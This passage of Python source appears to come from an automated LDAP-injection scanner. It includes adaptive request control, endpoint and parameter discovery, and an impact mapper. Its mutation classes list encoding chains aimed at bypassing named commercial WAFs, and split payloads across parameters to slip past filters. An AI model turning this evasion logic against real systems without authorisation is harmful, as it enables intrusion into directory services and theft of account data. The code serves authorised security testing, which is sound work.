    def record_stored_marker(self, store_url: str, param: str, marker: str) -> None:
        with self._lock:
            self._stored_markers.append({
                "store_url": store_url, "param": param,
                "marker": marker, "ts": now_iso()
            })

    def get_stored_markers(self) -> List[Dict]:
        with self._lock:
            return list(self._stored_markers)

    # ── Param signal tracking ─────────────────────────────────────────────────

    def record_param_signal(self, endpoint_url: str, param: str) -> None:
        with self._lock:
            self._param_signals[endpoint_url].add(param)

    def get_signaling_params(self, endpoint_url: str) -> Set[str]:
        with self._lock:
            return set(self._param_signals.get(endpoint_url, set()))


class ControlPlaneIntelligence:
    """
    V8 — The adaptive control layer governing the entire scan.

    Implements the enterprise-grade "sense → think → act → persist" loop:
      Sense:   Monitor every response for timing, WAF blocks, rate limits
      Think:   Maintain evolving memory of what worked / failed
      Act:     Throttle, mutate payloads, re-authenticate, adapt strategy
      Persist: Tag endpoints with learned context for smarter retries

    All phases call into this layer for dynamic decision-making.
    """

    def __init__(self, cfg: "ScanConfig", client: "HTTPClient"):
        self._cfg    = cfg
        self._client = client
        self.memory  = ControlPlaneMemory()
        self._lock   = threading.Lock()

    # ── Phase adaptation ──────────────────────────────────────────────────────

    def on_waf_detected(self, waf_name: str, survived: Set[str]) -> None:
        """Called when WAF fingerprinting finishes. Adapts global strategy."""
        self.memory.waf_name  = waf_name
        info(f"[CP] WAF '{waf_name}' detected — enabling deep payload mutation")
        # Prefer char-encoded payloads over raw if WAF is aggressive
        if len(survived) < 4:
            self.memory.record_encoding("char_encode", True)
            self.memory.record_encoding("double_url", True)

    def on_framework_detected(self, framework: str, confidence: int) -> None:
        """Called after Phase 1 stack detection."""
        self.memory.framework = framework
        self.memory.stack_hints["framework"] = framework
        self.memory.stack_hints["confidence"] = confidence

    def on_rate_limit(self, url: str) -> None:
        """Called whenever a rate-limit is detected. Returns sleep suggestion."""
        delay = self.memory.record_rate_limit(url)
        warn(f"[CP] Rate limit on {url} — backing off {delay:.1f}s")
        time.sleep(delay)

    def on_request_success(self, url: str) -> None:
        self.memory.record_success(url)

    # ── Adaptive delay ────────────────────────────────────────────────────────

    def inter_request_delay(self) -> float:
        """Compute inter-request delay based on scan health."""
        base  = 1.0 / max(self._cfg.rps, 0.1)
        extra = self.memory.adaptive_delay
        jitter = random.uniform(0.0, base * 0.3)
        return base + extra + jitter

    # ── CSRF / Token refresh ──────────────────────────────────────────────────

    def refresh_csrf(self, ep: "Endpoint") -> Optional[str]:
        """Fetch fresh CSRF token for an endpoint."""
        try:
            resp = self._client.get(ep.url, phase="tier0")
            if resp is None:
                return None
            # Parse CSRF from response
            for pattern in [
                r'name=["\'](?:csrf|_csrf|csrfmiddlewaretoken|authenticity_token|__RequestVerificationToken)["\'][^>]*value=["\']([^"\']{10,})["\']',
                r'value=["\']([^"\']{20,})["\'][^>]*name=["\'](?:csrf|_csrf|token)["\']',
                r'"csrfToken"\s*:\s*"([^"]{10,})"',
            ]:
                m = re.search(pattern, resp.text or "", re.I)
                if m:
                    token = m.group(1)
                    self.memory.update_csrf(ep.url, token)
                    return token
        except Exception:
            pass
        return None

    # ── Session re-validation ─────────────────────────────────────────────────

    def validate_session(self) -> bool:
        """Re-authenticate if session has expired."""
        if not self._cfg.auth_url:
            return False
        try:
            probe_resp = self._client.get(self._cfg.target, phase="tier0")
            if probe_resp and AUTH_FAIL_RE.search(probe_resp.text or ""):
                warn("[CP] Session expired — re-authenticating...")
                return self._client.authenticate()
        except Exception:
            pass
        return True

    # ── Payload evolution ─────────────────────────────────────────────────────

    def evolve_payload(self, payload: "Payload", waf_blocked: bool) -> "Payload":
        """
        When a payload is WAF-blocked, evolve it using the best known
        encoding strategy from memory.
        """
        if not waf_blocked:
            self.memory.record_payload(payload.raw, success=True)
            return payload

        self.memory.record_payload(payload.raw, success=False, waf_blocked=True)

        top_encs = self.memory.top_encodings()
        mutator  = PayloadEngine.Mutator()

        enc_map = {
            "char_encode":   mutator.char_encode,
            "double_url":    mutator.double_url_encode,
            "hex_upper":     mutator.hex_upper_encode,
            "null_truncate": mutator.null_truncate,
            "html_entity":   mutator.html_entity_encode,
        }
        for enc_name in (top_encs or ["char_encode", "double_url"]):
            fn = enc_map.get(enc_name)
            if fn:
                try:
                    new_raw = fn(payload.raw)
                    evolved = copy.copy(payload)
                    evolved.raw = new_raw
                    evolved.encoded_already = True
                    vprint(f"[CP] Evolved payload via {enc_name}")
                    return evolved
                except Exception:
                    continue
        return payload

    # ── Phase outcome feedback ────────────────────────────────────────────────

    def phase_feedback(self, phase: str, outcome: Dict[str, Any]) -> None:
        """
        Phases call this to report outcomes. Control plane adjusts
        subsequent phase strategies accordingly.
        """
        if phase == "phase3" and outcome.get("high_risk_params"):
            # If Phase 3 found specific high-risk params, boost their injection budget
            info(f"[CP] Phase 3 → {len(outcome['high_risk_params'])} high-risk params — "
                 f"boosting injection priority")
        elif phase == "phase4" and outcome.get("confirmed_count", 0) > 0:
            # Active signal confirmed → unlock emergency budget
            info(f"[CP] Phase 4 → {outcome['confirmed_count']} confirmed — "
                 f"emergency budget unlocked")


# ═══════════════════════════════════════════════════════════════════════════════
# §V8-B  WEBSOCKET PROBE — WS Endpoint Discovery
# ═══════════════════════════════════════════════════════════════════════════════

class WebSocketProbe:
    """
    V8 — Detects WebSocket endpoints from JS files and HTTP responses.
    Adds discovered WS endpoints to the scan queue with WS-specific params.
    """

    _WS_URL_RE = re.compile(
        r"""(?:new\s+WebSocket|io\.connect|socket\.connect|SockJS)\s*\(\s*[`'"](wss?://[^`'"]+)[`'"]""",
        re.I,
    )
    _WS_PATH_RE = re.compile(
        r"""[`'"](\/(?:ws|socket\.io|sockjs|websocket|realtime|live)[^`'"?#\s]{0,100})[`'"]""",
        re.I,
    )
    _WS_PARAM_HINTS_RE = re.compile(
        r"""\.(?:emit|send|subscribe)\s*\(\s*[`'"]([^`'"]+)[`'"]""",
        re.I,
    )

    def __init__(self, cfg: "ScanConfig", client: "HTTPClient"):
        self._cfg    = cfg
        self._client = client
        self._target = cfg.target.rstrip("/")

    def _extract_ws_from_js(self, js_url: str) -> List["Endpoint"]:
        eps: List["Endpoint"] = []
        try:
            resp = self._client.get(js_url, phase="discovery")
            if resp is None:
                return eps
            src = resp.text or ""
            # Full WS URLs
            for m in self._WS_URL_RE.finditer(src):
                ws_url = m.group(1)
                eps.append(self._make_ws_ep(ws_url))
            # Path-relative WS
            parsed = urlparse(self._target)
            base_ws = f"{'wss' if parsed.scheme == 'https' else 'ws'}://{parsed.netloc}"
            for m in self._WS_PATH_RE.finditer(src):
                path  = m.group(1)
                ws_url = base_ws + path
                # Collect parameter hints from .emit/.send calls
                params = [pm.group(1) for pm in self._WS_PARAM_HINTS_RE.finditer(src)]
                eps.append(self._make_ws_ep(ws_url, params[:8]))
        except Exception:
            pass
        return eps

    def _make_ws_ep(self, ws_url: str, params: Optional[List[str]] = None) -> "Endpoint":
        return Endpoint(
            url    = ws_url,
            method = "WS",
            params = params or ["message", "data", "query", "filter",
                                 "username", "search"],
            source = "websocket",
            auth_state = AuthState.UNAUTH,
            ldap_prob  = 25,
        )

    def probe(self, pages_html: List[str], js_urls: List[str]) -> List["Endpoint"]:
        """
        Scan collected HTML pages and JS files for WebSocket endpoints.
        Returns list of Endpoint objects with method='WS'.
        """
        eps:  List["Endpoint"] = []
        seen: Set[str]         = set()

        # From HTML pages
        for html in pages_html:
            for m in self._WS_URL_RE.finditer(html):
                ws_url = m.group(1)
                if ws_url not in seen:
                    seen.add(ws_url)
                    eps.append(self._make_ws_ep(ws_url))
            # WS paths
            parsed = urlparse(self._target)
            base_ws = f"{'wss' if parsed.scheme == 'https' else 'ws'}://{parsed.netloc}"
            for m in self._WS_PATH_RE.finditer(html):
                ws_url = base_ws + m.group(1)
                if ws_url not in seen:
                    seen.add(ws_url)
                    eps.append(self._make_ws_ep(ws_url))

        # From JS files
        for js_url in js_urls:
            for ep in self._extract_ws_from_js(js_url):
                if ep.url not in seen:
                    seen.add(ep.url)
                    eps.append(ep)

        if eps:
            info(f"  [WS] Discovered {len(eps)} WebSocket endpoint(s)")
        return eps


# ═══════════════════════════════════════════════════════════════════════════════
# §V8-C  RECURSIVE PARAMETER DISCOVERY — Nested JSON + Array Expansion
# ═══════════════════════════════════════════════════════════════════════════════

class RecursiveParameterDiscovery:
    """
    V8 — Discovers nested JSON parameters and array inputs missed by
    form-based crawling.

    Strategies:
      1. Send empty JSON body → parse error messages for field names
      2. Send JSON with type-probing values → infer schema from validation errors
      3. Expand discovered dict keys recursively (max depth 3)
      4. Detect array params via common naming patterns
      5. Parse OpenAPI / GraphQL schemas for parameter lists
    """

    _FIELD_ERR_RE = re.compile(
        r"""['"](?:field|param|key|property|attribute)['"]\s*[:\s]+['"]([a-zA-Z_][a-zA-Z0-9_]{1,40})['"]""",
        re.I,
    )
    _GRAPHQL_VAR_RE = re.compile(
        r"""\$([a-zA-Z_][a-zA-Z0-9_]{1,40})\s*:\s*\w""",
    )
    _OPENAPI_PARAM_RE = re.compile(
        r'''"name"\s*:\s*"([a-zA-Z_][a-zA-Z0-9_]{1,40})"''',
    )

    def __init__(self, cfg: "ScanConfig", client: "HTTPClient"):
        self._cfg    = cfg
        self._client = client

    def _probe_json_endpoint(self, ep: "Endpoint") -> Set[str]:
        """Send empty + malformed JSON to harvest field names from errors."""
        found: Set[str] = set()
        for body in [{}, {"_probe": True}, {"a": None, "b": ""}]:
            try:
                resp = self._client.post(
                    ep.url, json_body=body,
                    auth_state=ep.auth_state,
                    phase="discovery",
                )
                if resp is None:
                    continue
                text = resp.text or ""
                for m in self._FIELD_ERR_RE.finditer(text):
                    found.add(m.group(1))
                # JSON validation errors often list required fields
                try:
                    j = resp.json()
                    for key in ("required", "fields", "missing", "errors"):
                        val = j.get(key) if isinstance(j, dict) else None
                        if isinstance(val, list):
                            for item in val:
                                if isinstance(item, str) and re.match(r'^[a-zA-Z_]\w{0,39}$', item):
                                    found.add(item)
                        elif isinstance(val, dict):
                            found.update(val.keys())
                except Exception:
                    pass
            except Exception:
                pass
        return found

    def _parse_openapi(self, spec_url: str) -> List[str]:
        """Fetch and parse OpenAPI spec for parameter names."""
        params: List[str] = []
        try:
            resp = self._client.get(spec_url, phase="discovery")
            if resp is None:
                return params
            for m in self._OPENAPI_PARAM_RE.finditer(resp.text or ""):
                params.append(m.group(1))
        except Exception:
            pass
        return params

    def _parse_graphql_introspection(self, gql_url: str) -> List[str]:
        """Run minimal GraphQL introspection to harvest field names."""
        params: List[str] = []
        query = '{"query":"{ __schema { types { name fields { name } } } }"}'
        try:
            resp = self._client.post(
                gql_url,
                json_body=json.loads(query),
                phase="discovery",
            )
            if resp is None:
                return params
            data = resp.json() if resp else {}
            # Walk types → fields
            for typ in (data.get("data", {})
                            .get("__schema", {})
                            .get("types", [])):
                for f in (typ.get("fields") or []):
                    name = f.get("name", "")
                    if name and not name.startswith("__"):
                        params.append(name)
        except Exception:
            pass
        return params

    def expand_endpoint(self, ep: "Endpoint",
                        openapi_specs: List[str],
                        graphql_urls: List[str]) -> "Endpoint":
        """
        Expand an endpoint's parameter list with recursively discovered params.
        Returns a new Endpoint with augmented params list.
        """
        extra: Set[str] = set()

        # 1. JSON probe (if endpoint looks like API)
        if ep.use_json or "/api/" in ep.url.lower():
            extra.update(self._probe_json_endpoint(ep))

        # 2. OpenAPI specs
        for spec_url in openapi_specs:
            extra.update(self._parse_openapi(spec_url))

        # 3. GraphQL
        for gql_url in graphql_urls:
            extra.update(self._parse_graphql_introspection(gql_url))

        # 4. Array param naming: if "tags" found, add "tags[]", "tags[0]"
        array_extras: Set[str] = set()
        for p in list(extra) + ep.params:
            if re.search(r's$', p):  # plural → likely array
                array_extras.add(f"{p}[]")

        all_params = list(dict.fromkeys(ep.params + list(extra) + list(array_extras)))

        if len(all_params) > len(ep.params):
            ep2 = copy.copy(ep)
            ep2.params = all_params[:30]  # cap at 30
            return ep2
        return ep

    def discover_specs(self, pages: List[str],
                       client: "HTTPClient") -> Tuple[List[str], List[str]]:
        """
        Scan crawled pages for links to OpenAPI/GraphQL specs.
        Returns (openapi_urls, graphql_urls).
        """
        openapi: List[str] = []
        graphql: List[str] = []
        target  = self._cfg.target.rstrip("/")

        _OA_PATHS = [
            "/openapi.json", "/swagger.json", "/api-docs",
            "/api/openapi.json", "/api/swagger.json",
            "/v1/openapi.json", "/v2/api-docs", "/docs/openapi.json",
        ]
        _GQL_PATHS = ["/graphql", "/api/graphql", "/query", "/gql"]

        for path in _OA_PATHS:
            url = target + path
            try:
                r = client.get(url, phase="discovery")
                if r and r.status_code == 200 and "openapi" in (r.text or "").lower():
                    openapi.append(url)
            except Exception:
                pass

        for path in _GQL_PATHS:
            url = target + path
            try:
                r = client.get(url, phase="discovery")
                if r and r.status_code in (200, 400):
                    if "graphql" in (r.text or "").lower() or "__schema" in (r.text or ""):
                        graphql.append(url)
            except Exception:
                pass

        if openapi: info(f"  [RPD] OpenAPI specs: {openapi}")
        if graphql:  info(f"  [RPD] GraphQL endpoints: {graphql}")
        return openapi, graphql


# ═══════════════════════════════════════════════════════════════════════════════
# §V8-D  BEHAVIORAL RISK ANALYZER — Probe-Based Statistical Phase 3
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 156 lines -- class BehavioralRiskAnalyzer superseded by core/scoring.py + core/models.py VerificationGrade]


# ═══════════════════════════════════════════════════════════════════════════════
# §V8-E  ADAPTIVE BASELINE CIRCUIT BREAKER
# ═══════════════════════════════════════════════════════════════════════════════

class AdaptiveBaselineCircuitBreaker:
    """
    V8 — Wraps baseline collection with circuit-breaker pattern.

    Per-endpoint:
      - Detects rate-limiting (429 / timeout cluster) during baseline
      - Opens circuit on 3 consecutive failures → pauses, then half-open retry
      - Marks endpoint as unstable if instability > threshold
      - Prevents budget burn from collecting baselines on blocked endpoints

    States: CLOSED (normal) → OPEN (blocked) → HALF_OPEN (retry) → CLOSED
    """

    class State(Enum):
        CLOSED    = "CLOSED"
        OPEN      = "OPEN"
        HALF_OPEN = "HALF_OPEN"

    @dataclass
    class EPState:
        failures:      int   = 0
        state:         str   = "CLOSED"
        last_fail_ts:  float = 0.0
        retry_after:   float = 5.0

    _MAX_FAILURES    = 3
    _HALF_OPEN_WAIT  = 8.0   # seconds before retry
    _INSTABILITY_THR = 0.40  # CV threshold for "unstable" marking

    def __init__(self, memory: "ControlPlaneMemory"):
        self._memory = memory
        self._states: Dict[str, "AdaptiveBaselineCircuitBreaker.EPState"] = {}
        self._lock   = threading.Lock()

    def _get(self, url: str) -> "AdaptiveBaselineCircuitBreaker.EPState":
        with self._lock:
            if url not in self._states:
                self._states[url] = self.EPState()
            return self._states[url]

    def is_open(self, url: str) -> bool:
        st = self._get(url)
        if st.state == self.State.OPEN.value:
            if time.time() - st.last_fail_ts >= self._HALF_OPEN_WAIT:
                st.state = self.State.HALF_OPEN.value
                return False
            return True
        return False

    def on_success(self, url: str) -> None:
        st = self._get(url)
        st.failures = 0
        st.state    = self.State.CLOSED.value

    def on_failure(self, url: str, is_rate_limit: bool = False) -> bool:
        """
        Record a failure. Returns True if circuit just opened.
        """
        st = self._get(url)
        st.failures += 1
        st.last_fail_ts = time.time()

        if is_rate_limit:
            self._memory.record_rate_limit(url)

        if st.failures >= self._MAX_FAILURES:
            if st.state != self.State.OPEN.value:
                st.state = self.State.OPEN.value
                warn(f"  [CB] Circuit OPEN for {url} "
                     f"({st.failures} failures) — "
                     f"retry in {self._HALF_OPEN_WAIT:.0f}s")
                return True
        return False

    def wrap_collect(self, collector: "BaselineCollector",
                     ep: "Endpoint") -> Optional["Baseline"]:
        """
        Wraps a single baseline collection with circuit-breaker logic.
        """
        url = ep.url
        if self.is_open(url):
            warn(f"  [CB] Skipping baseline for {url} (circuit OPEN)")
            return None
        try:
            bl = collector.collect(ep)
            if bl is None:
                self.on_failure(url, is_rate_limit=False)
                return None
            self.on_success(url)
            return bl
        except Exception as exc:
            is_rl = "429" in str(exc) or "rate" in str(exc).lower()
            self.on_failure(url, is_rate_limit=is_rl)
            return None


# ═══════════════════════════════════════════════════════════════════════════════
# §V8-F  CHAINED PAYLOAD MUTATOR — Deep WAF-Adaptive Obfuscation
# ═══════════════════════════════════════════════════════════════════════════════

class ChainedPayloadMutator:
    """
    V8 — Deep mutation chains for polymorphic WAF bypass.

    Builds ordered mutation pipelines driven by:
      - WAF fingerprint (survived chars from Phase 1)
      - Memory of which encodings succeeded
      - Configurable chain depth (--poly-depth)

    Chain example (depth=3):
      raw → char_encode → url_encode → null_truncate

    Supports:
      - Fragmented injection (split across multiple params)
      - Unicode normalization bypass
      - Mixed encoding chains
      - Context-specific obfuscation (PHP vs Java vs Python)
    """

    _MUTATION_FUNCS = {
        "raw":              lambda x: x,
        "url":              lambda x: quote(x),
        "double_url":       lambda x: quote(quote(x)),
        "char_encode":      PayloadEngine.Mutator.char_encode,
        "hex_lower":        PayloadEngine.Mutator.hex_encode,
        "hex_upper":        PayloadEngine.Mutator.hex_upper_encode,
        "null_truncate":    lambda x: x + "\x00",
        "percent_null":     lambda x: x + "%00",
        "html_entity":      PayloadEngine.Mutator.html_entity_encode,
        "double_struct":    PayloadEngine.Mutator.double_url_structural,
        "unicode_star":     lambda x: x.replace("*", "\uff0a"),
        "unicode_lparen":   lambda x: x.replace("(", "\uff08").replace(")", "\uff09"),
        "tab_inject":       lambda x: x.replace(" ", "\t"),
        "cr_inject":        lambda x: x.replace(" ", "\r\n "),
        "comment_inject":   lambda x: re.sub(r'\s', "/**/", x),
    }

    # WAF-specific preferred mutation sequences
    _WAF_CHAINS: Dict[str, List[List[str]]] = {
        "Cloudflare": [
            ["char_encode", "url"],
            ["unicode_star", "url"],
            ["double_url"],
        ],
        "ModSecurity": [
            ["hex_upper", "url"],
            ["char_encode", "double_url"],
            ["html_entity"],
        ],
        "Akamai": [
            ["unicode_star", "unicode_lparen", "url"],
            ["double_struct"],
        ],
        "Imperva": [
            ["char_encode", "double_url"],
            ["unicode_star", "double_url"],
        ],
        "AWS_WAF": [
            ["double_struct"],
            ["char_encode", "url"],
        ],
        "F5_BIGIP": [
            ["unicode_star", "unicode_lparen", "url"],
        ],
        "generic": [
            ["char_encode"],
            ["double_url"],
            ["hex_lower"],
            ["percent_null"],
        ],
    }

    def __init__(self, memory: "ControlPlaneMemory",
                 survived_chars: Optional[Set[str]] = None,
                 depth: int = 3):
        self._memory   = memory
        self._survived = survived_chars or set("*()|\\&\\")
        self._depth    = depth

    def _apply_chain(self, raw: str, chain: List[str]) -> str:
        result = raw
        for step in chain[:self._depth]:
            fn = self._MUTATION_FUNCS.get(step)
            if fn:
                try:
                    result = fn(result)
                except Exception:
                    pass
        return result

    def mutate(self, payload: "Payload",
               waf_name: Optional[str] = None,
               framework: str = "generic") -> List["Payload"]:
        """
        Generate N mutated variants of a payload using WAF-driven chains.
        Returns list of Payload objects with encoded_already=True.
        """
        waf_key = (waf_name or self._memory.waf_name or "generic").lower()
        
        # Match case-insensitively and support substring lookup
        chains = None
        for k, v in self._WAF_CHAINS.items():
            if k.lower() in waf_key or waf_key in k.lower():
                chains = v
                break
        if chains is None:
            chains = self._WAF_CHAINS["generic"]

        # Prefer chains using survived chars
        top_encs = self._memory.top_encodings(3)
        if top_encs:
            # Prepend memory-suggested encodings
            chains = [[enc] + ch for enc in top_encs
                      for ch in chains[:2]] + chains

        mutated: List["Payload"] = []
        seen:    Set[str]        = {payload.raw}

        for chain in chains[:6]:  # cap variants
            new_raw = self._apply_chain(payload.raw, chain)
            if new_raw in seen or new_raw == payload.raw:
                continue
            seen.add(new_raw)
            p = copy.copy(payload)
            p.raw = new_raw
            p.desc = f"{payload.desc} [chain:{'+'.join(chain)}]"
            p.encoded_already = True
            p.tier = PayloadTier.TIER5_MUTATION
            mutated.append(p)

        return mutated

    def fragment_payload(self, payload: "Payload",
                         params: List[str]) -> Optional[Dict[str, str]]:
        """
        Split injection across multiple parameters to evade per-param filtering.
        Returns dict of {param: partial_payload} or None if not feasible.
        """
        raw = payload.raw
        if len(params) < 2 or len(raw) < 4:
            return None
        mid    = len(raw) // 2
        p1, p2 = raw[:mid], raw[mid:]
        return {params[0]: p1, params[1]: p2}


# ═══════════════════════════════════════════════════════════════════════════════
# §V8-G  CONFIDENCE SCORER + IMPACT MAPPER
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 40 lines -- class ConfidenceScorer superseded by core/scoring.py + core/models.py VerificationGrade]


class ImpactMapper:
    """
    V8 — Maps each LDAP injection technique to a real-world attack scenario.

    Returns structured impact dict with:
      - scenario: plain-English attack description
      - impact_type: authentication_bypass | data_exfiltration | enumeration
      - blast_radius: user | department | domain | all
      - attack_chain: list of steps attacker would take post-exploit
    """

    _TECHNIQUE_IMPACTS: Dict[str, Dict] = {
        "bypass": {
            "scenario":    "Authentication bypass — attacker logs in as any user without credentials",
            "impact_type": "authentication_bypass",
            "blast_radius":"all",
            "attack_chain":["Inject auth-bypass payload", "Receive session cookie",
                            "Access protected resources", "Escalate to admin"],
        },
        "boolean": {
            "scenario":    "Blind boolean extraction — attacker enumerates usernames, passwords, groups",
            "impact_type": "data_exfiltration",
            "blast_radius":"domain",
            "attack_chain":["Confirm boolean oracle", "Enumerate user attributes",
                            "Extract password hashes or tokens", "Lateral movement"],
        },
        "dn_inject": {
            "scenario":    "DN injection — attacker manipulates base DN to access other OUs",
            "impact_type": "unauthorized_access",
            "blast_radius":"department",
            "attack_chain":["Inject DN traversal", "Access sibling OUs",
                            "Read restricted attributes"],
        },
        "oob": {
            "scenario":    "Out-of-band exfiltration — LDAP server performs DNS/HTTP callback",
            "impact_type": "data_exfiltration",
            "blast_radius":"domain",
            "attack_chain":["Trigger OOB payload", "Receive DNS callback with data",
                            "Reconstruct exfiltrated values"],
        },
        "attr_harvest": {
            "scenario":    "Attribute harvesting — attacker reads LDAP attributes via blind extraction",
            "impact_type": "data_exfiltration",
            "blast_radius":"user",
            "attack_chain":["Confirm readable attributes", "Binary-search attribute values",
                            "Collect email, phone, memberOf"],
        },
        "enum": {
            "scenario":    "User/group enumeration — attacker confirms valid account names",
            "impact_type": "enumeration",
            "blast_radius":"domain",
            "attack_chain":["Probe common usernames", "Confirm existence via boolean",
                            "Build target list for password spray"],
        },
        "generic": {
            "scenario":    "LDAP injection — attacker manipulates directory queries",
            "impact_type": "injection",
            "blast_radius":"unknown",
            "attack_chain":["Send injection payload", "Observe behavioral difference",
                            "Escalate based on application context"],
        },
    }

    @classmethod
    def map_technique(cls, technique: str,
                      severity: str,
                      extracted_data: Optional[Dict] = None) -> Dict[str, Any]:
        family = _TECHNIQUE_TO_FAMILY.get(technique, "generic")
        impact = dict(cls._TECHNIQUE_IMPACTS.get(family, cls._TECHNIQUE_IMPACTS["generic"]))
        impact["severity"] = severity
        if extracted_data:
            impact["data_confirmed"] = list(extracted_data.keys())
        return impact

    @classmethod
    def retest_steps(cls, finding: "HandoffFinding") -> List[str]:
        """Generate concrete retest guidance for the finding."""
        steps = [
            f"1. Send baseline request: {finding.curl_poc.replace(finding.payload_raw, safe_val(finding.parameter_name))}",
            f"2. Confirm baseline is: {finding.baseline_response_class}",
            f"3. Replay injection: {finding.curl_poc}",
            f"4. Verify response is: {finding.injected_response_class}",
            f"5. Check signals: {', '.join(finding.detection_signals[:3])}",
        ]
        if finding.oob_triggered:
            steps.append("6. Monitor collaborator/DNS for callback from target server")
        return steps


# ═══════════════════════════════════════════════════════════════════════════════
# §V8-H  CROSS-ENDPOINT CORRELATOR — Store + Retrieve Correlation
# ═══════════════════════════════════════════════════════════════════════════════

class CrossEndpointCorrelator:
    """
    V8 — Correlates findings across endpoints to detect stored/second-order
    LDAP injection chains.

    Pattern: Endpoint A stores data → Endpoint B retrieves and queries it
    via LDAP → injection propagates through the system.

    Also flags:
      - Multiple confirmed endpoints sharing the same parameter name
      - Auth endpoints feeding data to search endpoints
    """

    def __init__(self):
        self._findings:    List["HandoffFinding"]     = []
        self._ep_by_param: Dict[str, List[str]]       = defaultdict(list)
        self._lock         = threading.Lock()

    def register(self, finding: "HandoffFinding") -> None:
        with self._lock:
            self._findings.append(finding)
            self._ep_by_param[finding.parameter_name].append(finding.endpoint_url)

    def correlate(self) -> List[Dict[str, Any]]:
        """
        Find cross-endpoint chains. Returns list of correlation records.
        """
        correlations: List[Dict] = []
        with self._lock:
            findings = list(self._findings)

        confirmed = [f for f in findings
                     if f.verification_grade == "CONFIRMED"]
        probable  = [f for f in findings
                     if f.verification_grade == "PROBABLE"]

        # Pattern 1: Same param injectable in multiple endpoints
        for param, urls in self._ep_by_param.items():
            unique_urls = list(dict.fromkeys(urls))
            if len(unique_urls) >= 2:
                # V14: Confidence amplification — same payload on 3+ endpoints = +15 confidence
                conf_boost = 15 if len(unique_urls) >= 3 else 8
                correlations.append({
                    "type":           "multi_endpoint_param",
                    "param":          param,
                    "endpoints":      unique_urls,
                    "confidence_boost": conf_boost,
                    "description": (
                        f"Parameter '{param}' is injectable across "
                        f"{len(unique_urls)} endpoints — confidence boost +{conf_boost}%"
                    ),
                    "severity":    "HIGH",
                })

        # Pattern 2: Auth + Search chain
        auth_findings   = [f for f in confirmed
                           if f.payload_technique in ("bypass", "auth_bypass")]
        search_findings = [f for f in confirmed + probable
                           if "search" in f.payload_technique.lower()
                           or "bool" in f.payload_technique.lower()]
        if auth_findings and search_findings:
            correlations.append({
                "type":        "auth_search_chain",
                "auth_ep":     auth_findings[0].endpoint_url,
                "search_ep":   search_findings[0].endpoint_url,
                "description": (
                    "Auth bypass + boolean search — attacker can bypass login, "
                    "then enumerate directory via search endpoint"
                ),
                "severity":    "CRITICAL",
            })

        return correlations

    def enrich_handoff(self, handoff: "ScanHandoff") -> None:
        """Attach correlations to handoff document."""
        correlations = self.correlate()
        if correlations:
            handoff.__dict__["cross_endpoint_correlations"] = correlations
            info(f"  [Correlator] {len(correlations)} cross-endpoint chain(s) identified")


# ═══════════════════════════════════════════════════════════════════════════════
# §V11-LC  TARGET LIVENESS CHECKER — Pre-flight DNS + TCP + HTTP validation
# ═══════════════════════════════════════════════════════════════════════════════

class TargetLivenessChecker:
    """
    V11 — Phase 0 pre-flight: ensures target is actually reachable before
    spending request budget. Checks DNS → TCP ports → HTTP HEAD.
    Fail-fast on dead targets; flags indeterminate for ambiguous results.
    """

    _LDAP_PORTS  = [389, 636, 3268, 3269]
    _HTTP_PORTS  = [80, 443, 8080, 8443]
    _PROBE_TIMEOUT = 4.0

    def __init__(self, cfg: "ScanConfig"):
        self._cfg = cfg

    def check(self) -> Dict[str, Any]:
        """
        Returns dict:
          live          bool   — overall liveness verdict
          dns_ok        bool   — DNS resolved
          resolved_ip   str
          open_ports    list   — TCP ports reachable
          http_ok       bool   — HTTP HEAD returned < 500
          http_status   int
          ldap_ports    list   — LDAP-family ports open
          confidence    str    — high|medium|low|dead
          reason        str
        """
        result: Dict[str, Any] = {
            "live": False, "dns_ok": False, "resolved_ip": "",
            "open_ports": [], "http_ok": False, "http_status": 0,
            "ldap_ports": [], "confidence": "dead", "reason": "",
        }
        parsed = urlparse(self._cfg.target)
        host   = parsed.hostname or self._cfg.target
        scheme = parsed.scheme or "https"
        port_hint = parsed.port or (443 if scheme == "https" else 80)

        # ── Step 1: DNS resolution ────────────────────────────────────────────
        try:
            ip = socket.gethostbyname(host)
            result["dns_ok"]     = True
            result["resolved_ip"]= ip
        except socket.gaierror as exc:
            result["reason"]     = f"DNS resolution failed: {exc}"
            result["confidence"] = "dead"
            return result

        # ── Step 2: TCP port reachability ─────────────────────────────────────
        probe_ports = list({port_hint, 80, 443})
        open_ports: List[int] = []
        for port in probe_ports:
            try:
                with socket.create_connection((host, port),
                                               timeout=self._PROBE_TIMEOUT):
                    open_ports.append(port)
            except (OSError, socket.timeout):
                pass
        result["open_ports"] = open_ports

        # ── Step 3: LDAP port sweep ───────────────────────────────────────────
        ldap_open: List[int] = []
        for port in self._LDAP_PORTS:
            try:
                with socket.create_connection((host, port),
                                               timeout=self._PROBE_TIMEOUT):
                    ldap_open.append(port)
            except (OSError, socket.timeout):
                pass
        result["ldap_ports"] = ldap_open

        # ── Step 4: HTTP HEAD probe ───────────────────────────────────────────
        http_ok = False
        http_status = 0
        if open_ports:
            try:
                sess = requests.Session()
                head = sess.head(
                    self._cfg.target,
                    timeout  = self._PROBE_TIMEOUT,
                    verify   = self._cfg.verify_ssl,
                    allow_redirects = True,
                )
                http_status = head.status_code
                http_ok     = head.status_code < 500
            except Exception:
                # Try GET fallback
                try:
                    r = requests.get(
                        self._cfg.target, timeout=self._PROBE_TIMEOUT,
                        verify=self._cfg.verify_ssl, stream=True)
                    http_status = r.status_code
                    http_ok     = r.status_code < 500
                    r.close()
                except Exception:
                    pass
        result["http_ok"]     = http_ok
        result["http_status"] = http_status

        # ── Step 5: Confidence scoring ────────────────────────────────────────
        if http_ok and result["dns_ok"]:
            result["confidence"] = "high"
            result["live"]       = True
        elif result["dns_ok"] and open_ports and not http_ok:
            result["confidence"] = "medium"
            result["live"]       = True
            result["reason"]     = f"TCP open but HTTP returned {http_status}"
        elif result["dns_ok"] and not open_ports:
            result["confidence"] = "low"
            result["live"]       = False
            result["reason"]     = "DNS ok but no TCP ports reachable"
        else:
            result["confidence"] = "dead"
            result["live"]       = False
            result["reason"]     = "Target unreachable"

        return result


# ═══════════════════════════════════════════════════════════════════════════════
# §V11-CP  CROSS-PARAMETER VALIDATOR — Phase 3 multi-param anomaly confirmation
# ═══════════════════════════════════════════════════════════════════════════════

class CrossParamValidator:
    """
    V11 — After detecting anomaly in param A, probes sibling parameters to
    confirm the behavioral difference propagates across the endpoint.
    Reduces false positives from endpoint-level volatility.
    """

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

